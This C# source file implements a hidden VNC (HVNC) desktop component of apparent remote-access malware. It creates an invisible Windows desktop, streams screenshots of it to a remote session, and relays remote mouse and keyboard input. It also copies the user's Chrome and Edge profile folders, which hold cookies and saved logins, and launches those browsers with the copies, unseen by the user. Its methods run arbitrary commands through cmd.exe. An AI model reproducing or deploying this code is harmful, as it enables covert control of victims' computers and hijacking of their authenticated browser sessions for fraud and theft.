#nullable disable

using System;
using System.Collections.Generic;
using System.Drawing;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Threading;
using System.Threading.Tasks;
using Vnc.Client.Helper;
using Vnc.Client.Native;
using Vnc.Common.Connection.Messages.Responses;

namespace Vnc.Client.Hvnc;

public class HiddenDesktop
{
	private readonly Vnc.Client.Connection.IClientSession _client;

	private class Window
	{
		public IntPtr Handle { get; set; }

		public User32.Rectangle Rectangle { get; set; }

		public bool ShouldBeDeleted { get; set; }
	}

	private readonly string _desktopName;

	private readonly IntPtr _hDesktop;

	private readonly IntPtr _hDesktopWindow;

	private readonly User32.Rectangle _desktopWindowRect;

	private readonly Size _desktopWindowSize;

	private readonly JpgCompression _jpgCompression;

	private CancellationTokenSource _cancellationToken;

	private IntPtr _currentWindow;

	private User32.Point _currentPoint;

	private int _fpsMode = 5;

	private bool _legacyMode;

	private static string _ChromiumBased = " --allow-no-sandbox-job --disable-3d-apis --disable-gpu --disable-d3d11";

	public HiddenDesktop(Vnc.Client.Connection.IClientSession client)
	{
		_client = client;
		_desktopName = Environment.UserName + Environment.MachineName;
		_hDesktop = User32.OpenDesktop(_desktopName, 0u, fInherit: true, 511u);
		if (_hDesktop == IntPtr.Zero)
		{
			_hDesktop = User32.CreateDesktop(_desktopName, IntPtr.Zero, IntPtr.Zero, 0, 511L, IntPtr.Zero);
		}
		User32.SetThreadDesktop(_hDesktop);
		_hDesktopWindow = User32.GetDesktopWindow();
		User32.GetWindowRect(_hDesktopWindow, out _desktopWindowRect);
		_desktopWindowSize = new Size(_desktopWindowRect.Width, _desktopWindowRect.Height);
		_jpgCompression = new JpgCompression(70L);
		_currentWindow = IntPtr.Zero;
		_currentPoint = default;
		User32.SetProcessDPIAware();
	}

	public async Task Start()
	{
		using var cancellation = new CancellationTokenSource();
		_cancellationToken = cancellation;
		while (!cancellation.IsCancellationRequested && _client.IsConnected)
		{
			if (_fpsMode != 0)
			{
				await Task.Delay(1000 / _fpsMode - 50);
			}
			using Bitmap img = await GetHiddenDesktop();
			await _client.SendMessageAsync(new DesktopResponse(_jpgCompression.Compress(img)));
		}
	}

	public void Stop()
	{
		_cancellationToken?.Cancel();
	}

	public async Task<Bitmap> GetHiddenDesktop()
	{
		return await Task.Run(() => GetHiddenDesktopInternal());
	}

	private Bitmap GetHiddenDesktopInternal()
	{
		User32.SetThreadDesktop(_hDesktop);
		Bitmap bitmap = new Bitmap(_desktopWindowSize.Width, _desktopWindowSize.Height);
		using Bitmap image = new Bitmap(_desktopWindowSize.Width, _desktopWindowSize.Height);
		using Graphics graphics = Graphics.FromImage(bitmap);
		using Graphics graphics2 = Graphics.FromImage(image);
		IntPtr hdc = graphics.GetHdc();
		IntPtr hdc2 = graphics2.GetHdc();
		foreach (Window item in GetWindowsZOrder())
		{
			if (User32.PrintWindow(item.Handle, hdc2, 3u))
			{
				Gdi32.BitBlt(hdc, item.Rectangle.left, item.Rectangle.top, item.Rectangle.Width, item.Rectangle.Height, hdc2, 0, 0, 13369376);
			}
		}
		return bitmap;
	}

	private IEnumerable<Window> GetWindowsZOrder()
	{
		List<Window> list = new List<Window>();
		IntPtr window = User32.GetWindow(User32.GetTopWindow(User32.GetDesktopWindow()), 1u);
		while ((window = User32.GetWindow(window, 3u)) != IntPtr.Zero)
		{
			if (User32.IsWindowVisible(window))
			{
				User32.GetWindowRect(window, out var rect);
				list.Add(new Window
				{
					Rectangle = rect,
					Handle = window
				});
			}
		}
		for (int i = 0; i < list.Count; i++)
		{
			for (int j = i + 1; j < list.Count; j++)
			{
				if (list[j].Rectangle.Contains(list[i].Rectangle))
				{
					list[i].ShouldBeDeleted = true;
					break;
				}
			}
		}
		return list.Where((Window x) => !x.ShouldBeDeleted);
	}

	public Task DoMouseEvent(int Msg, int wParam, int x, int y)
	{
		return Task.Run(() =>
		{
			DoMouseEventInternal(Msg, wParam, x, y);
		});
	}

	public static bool IsPointInTopRegion(IntPtr hwnd, int x, int y, int threshold = 133)
	{
		if (!User32.GetWindowRectEx(hwnd, out var rect))
		{
			return false;
		}
		if (x < rect.left || x > rect.right || y < rect.top || y > rect.bottom)
		{
			return false;
		}
		return y - rect.top < threshold;
	}

	private void DoMouseEventInternal(int Msg, int wParam, int x, int y, int maxDepth = 3)
	{
		User32.SetThreadDesktop(_hDesktop);
		User32.Point point = (_currentPoint = ((x != 0 || y != 0) ? new User32.Point(x, y) : _currentPoint));
		IntPtr intPtr = User32.WindowFromPoint(point);
		if (intPtr == IntPtr.Zero)
		{
			return;
		}
		IntPtr ancestor = User32.GetAncestor(intPtr, 2u);
		IntPtr lParam = User32.MakeLParam(_currentPoint.X, _currentPoint.Y);
		if (Msg == 514)
		{
			switch (User32.SendMessage(intPtr, 132, 0u, lParam))
			{
			case 20:
				User32.PostMessage(intPtr, 16, 0, new IntPtr(0));
				break;
			case 8:
				User32.PostMessage(intPtr, 274, 61472, new IntPtr(0));
				break;
			case 9:
			{
				User32.WINDOWPLACEMENT lpwndpl = default;
				User32.GetWindowPlacement(intPtr, ref lpwndpl);
				if ((lpwndpl.Flags & 3) == 0)
				{
					User32.PostMessage(intPtr, 274, 61728, new IntPtr(0));
				}
				else
				{
					User32.PostMessage(intPtr, 274, 61488, new IntPtr(0));
				}
				break;
			}
			}
		}
		if (_legacyMode)
		{
			_currentWindow = intPtr;
			IntPtr intPtr2 = _currentWindow;
			do
			{
				_currentWindow = intPtr2;
				User32.ScreenToClient(intPtr2, ref _currentPoint);
				intPtr2 = User32.ChildWindowFromPoint(intPtr2, _currentPoint);
			}
			while (!(intPtr2 == IntPtr.Zero) && !(intPtr2 == _currentWindow));
			lParam = User32.MakeLParam(_currentPoint.X, _currentPoint.Y);
			User32.PostMessage(_currentWindow, Msg, wParam, lParam);
		}
		else
		{
			DoMouseEvenChromiumBased(Msg, wParam, point, ancestor);
		}
	}

	private void DoMouseEvenChromiumBased(int Msg, int wParam, User32.Point ptScreen, IntPtr hBase, int maxDepth = 3)
	{
		IntPtr intPtr = hBase;
		User32.Point lpPoint = ptScreen;
		User32.ScreenToClient(hBase, ref lpPoint);
		if (maxDepth > 0)
		{
			IntPtr intPtr2 = hBase;
			User32.Point point = lpPoint;
			for (int i = 0; i < maxDepth; i++)
			{
				IntPtr intPtr3 = User32.ChildWindowFromPointEx(intPtr2, point, 7u);
				if (intPtr3 == IntPtr.Zero || intPtr3 == intPtr2)
				{
					break;
				}
				User32.Point lpPoints = point;
				User32.MapWindowPoints(intPtr2, intPtr3, ref lpPoints, 1);
				intPtr2 = intPtr3;
				point = lpPoints;
			}
			intPtr = intPtr2;
			lpPoint = point;
		}
		IntPtr lParam = User32.MakeLParam(lpPoint.X, lpPoint.Y);
		User32.SendMessage(intPtr, 512, 0u, lParam);
		if (Msg == 513 || Msg == 514)
		{
			User32.SendMessage(intPtr, Msg, (uint)wParam, lParam);
		}
		else
		{
			User32.PostMessage(intPtr, Msg, wParam, lParam);
		}
		_currentWindow = intPtr;
		_currentPoint = lpPoint;
	}

	public void DoKeyboardInput(int msg, int key)
	{
		User32.PostMessage(_currentWindow, msg, key, IntPtr.Zero);
	}

	public void StartProgram(string program)
	{
		User32.SetThreadDesktop(_hDesktop);
		User32.STARTUPINFO lpStartupInfo = new User32.STARTUPINFO
		{
			cb = Marshal.SizeOf<User32.STARTUPINFO>(),
			lpDesktop = _desktopName
		};
		User32.CreateProcess(null, $"cmd.exe /c start {program}", IntPtr.Zero, IntPtr.Zero, bInheritHandles: false, 0u, IntPtr.Zero, null, ref lpStartupInfo, out var _);
	}

	internal void StartRun()
	{
		User32.STARTUPINFO lpStartupInfo = new User32.STARTUPINFO
		{
			cb = Marshal.SizeOf<User32.STARTUPINFO>(),
			lpDesktop = _desktopName
		};
		User32.CreateProcess(null, "C:\\Windows\\System32\\rundll32.exe shell32.dll,#61", IntPtr.Zero, IntPtr.Zero, bInheritHandles: false, 0u, IntPtr.Zero, null, ref lpStartupInfo, out var _);
	}

	public void StartProgramSimple(string program)
	{
		User32.SetThreadDesktop(_hDesktop);
		User32.STARTUPINFO lpStartupInfo = new User32.STARTUPINFO
		{
			cb = Marshal.SizeOf<User32.STARTUPINFO>(),
			lpDesktop = _desktopName
		};
		User32.CreateProcess(null, program, IntPtr.Zero, IntPtr.Zero, bInheritHandles: false, 0u, IntPtr.Zero, null, ref lpStartupInfo, out var _);
	}

	public void StartChromium(string browser)
	{
		User32.SetThreadDesktop(_hDesktop);
		User32.STARTUPINFO lpStartupInfo = new User32.STARTUPINFO
		{
			cb = Marshal.SizeOf<User32.STARTUPINFO>(),
			lpDesktop = _desktopName
		};
		User32.CreateProcess(null, $"cmd.exe /c start {browser} {_ChromiumBased}", IntPtr.Zero, IntPtr.Zero, bInheritHandles: false, 0u, IntPtr.Zero, null, ref lpStartupInfo, out var _);
	}

	public void StartBravo()
	{
		User32.STARTUPINFO lpStartupInfo = new User32.STARTUPINFO
		{
			cb = Marshal.SizeOf<User32.STARTUPINFO>(),
			lpDesktop = _desktopName,
			dwFlags = 1,
			wShowWindow = 4
		};
		User32.CreateProcess(null, $"cmd.exe /c start Brave.exe {_ChromiumBased}", IntPtr.Zero, IntPtr.Zero, bInheritHandles: false, 0u, IntPtr.Zero, null, ref lpStartupInfo, out var _);
	}

	public void StartFireFox()
	{
		User32.STARTUPINFO lpStartupInfo = new User32.STARTUPINFO
		{
			cb = Marshal.SizeOf<User32.STARTUPINFO>(),
			lpDesktop = _desktopName
		};
		User32.CreateProcess(null, string.Format("cmd.exe /c start FireFox.exe ", _ChromiumBased), IntPtr.Zero, IntPtr.Zero, bInheritHandles: false, 0u, IntPtr.Zero, null, ref lpStartupInfo, out var _);
	}

	internal void StartChromeWithProfile()
	{
		User32.SetThreadDesktop(_hDesktop);
		try
		{
			string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Google", "Chrome");
			string path2 = Path.Combine(path, "User Data");
			string text = Path.Combine(path, _desktopName);
			if (Directory.Exists(path2))
			{
				DirectoryCopier.DeepCopyInternal(new DirectoryInfo(path2), text, _client.ReportStatusAsync);
			}
			User32.STARTUPINFO lpStartupInfo = new User32.STARTUPINFO
			{
				cb = Marshal.SizeOf<User32.STARTUPINFO>(),
				lpDesktop = _desktopName,
				dwFlags = 1,
				wShowWindow = 4
			};
			User32.CreateProcess(null, $"cmd.exe /c start chrome.exe  {_ChromiumBased} --user-data-dir={text}", IntPtr.Zero, IntPtr.Zero, bInheritHandles: false, 0u, IntPtr.Zero, null, ref lpStartupInfo, out var _);
		}
		catch (Exception)
		{
		}
	}

	internal void StartEdgeWithProfile(string browser)
	{
		User32.SetThreadDesktop(_hDesktop);
		try
		{
			string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Microsoft", "Edge");
			string path2 = Path.Combine(path, "User Data");
			string text = Path.Combine(path, _desktopName);
			if (Directory.Exists(path2))
			{
				DirectoryCopier.DeepCopyInternal(new DirectoryInfo(path2), text, _client.ReportStatusAsync);
			}
			User32.STARTUPINFO lpStartupInfo = new User32.STARTUPINFO
			{
				cb = Marshal.SizeOf<User32.STARTUPINFO>(),
				lpDesktop = _desktopName,
				dwFlags = 1,
				wShowWindow = 4
			};
			User32.CreateProcess(null, $"cmd.exe /c start {browser} --user-data-dir=\"{text}\" {_ChromiumBased} ", IntPtr.Zero, IntPtr.Zero, bInheritHandles: false, 0u, IntPtr.Zero, null, ref lpStartupInfo, out var _);
		}
		catch (Exception)
		{
		}
	}

	internal void UpdateMode(int mode)
	{
		_fpsMode = mode;
	}

	internal void UpdateInputMode(bool isLegacy)
	{
		_legacyMode = isLegacy;
	}
}
